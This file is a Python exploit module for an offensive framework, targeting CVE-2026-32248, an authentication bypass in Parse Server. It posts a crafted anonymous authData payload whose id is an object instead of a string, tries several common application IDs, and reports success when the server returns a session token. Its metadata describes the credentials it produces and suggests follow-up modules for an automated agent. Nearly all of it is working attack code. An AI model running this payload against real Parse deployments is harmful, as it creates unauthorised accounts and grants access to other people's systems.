#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-32248 — Parse Server anonymous authData non-string id bypass."""

from __future__ import annotations

import json
import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Parse Server CVE-2026-32248 auth bypass",
        "description": (
            "Creates user via anonymous authData id object (non-string id bypass)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-32248"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-32248"],
        "tags": ["parse-server", "auth-bypass", "cve-2026-32248", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["credentials"],
            "chain": {
                "suggested_followups": ["scanner/http/parse_server_cve_2026_32248_detect"],
            },
        },
    }

    application_id = OptString(
        "",
        "X-Parse-Application-Id (auto: test common values)",
        required=False,
    )

    def _app_ids(self) -> list[str]:
        custom = str(self.application_id or "").strip()
        if custom:
            return [custom]
        return ["parse", "myAppId", "applicationId", "test"]

    def run(self):
        key = secrets.token_hex(3)
        val = secrets.token_hex(4)
        payload = json.dumps({"authData": {"anonymous": {"id": {key: val}}}})
        for app_id in self._app_ids():
            r = self.http_request(
                "POST",
                "/parse/users",
                headers={
                    "X-Parse-Application-Id": app_id,
                    "Content-Type": "application/json",
                },
                data=payload,
                allow_redirects=False,
            )
            if not r or int(r.status_code or 0) != 201:
                continue
            body = r.text or ""
            if '"objectId"' in body and '"sessionToken"' in body:
                if "Invalid authData id" in body:
                    continue
                print_success(f"Parse user created with app id {app_id}")
                self.set_info(
                    severity="critical",
                    cve="CVE-2026-32248",
                    application_id=app_id,
                )
                return True
        print_error("User creation bypass failed")
        return False